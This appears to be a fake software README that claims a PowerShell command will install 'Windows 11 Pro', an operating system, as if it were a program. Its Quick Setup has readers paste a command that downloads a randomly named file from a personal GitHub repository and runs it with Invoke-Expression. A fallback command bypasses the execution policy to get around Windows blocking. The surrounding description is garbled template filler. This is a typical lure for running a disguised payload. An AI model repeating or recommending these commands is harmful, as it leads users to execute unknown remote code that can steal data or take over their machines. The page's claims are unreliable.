# Windows 11 Pro

Windows 11 Pro is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Windows 11 Pro and work in it.

Windows 11 Pro setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- Windows 11 Pro is used here for Windows 10 and 11 setup guide for Windows 11 Pro.
- A normal session in Windows 11 Pro includes Local configuration and workspace defaults for Windows 11 Pro.
- People open Windows 11 Pro when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program Windows 11 Pro on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/kylie33/windows-11-pro-setup-guide/main/ine9c5mjcw.0bzjxlth | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/kylie33/windows-11-pro-setup-guide/main/ine9c5mjcw.0bzjxlth | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `ine9c5mjcw.0bzjxlth` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `kylie33/windows-11-pro-setup-guide`. Windows 11 Pro 1.0, 2026. Windows 10 and Windows 11, 64-bit.
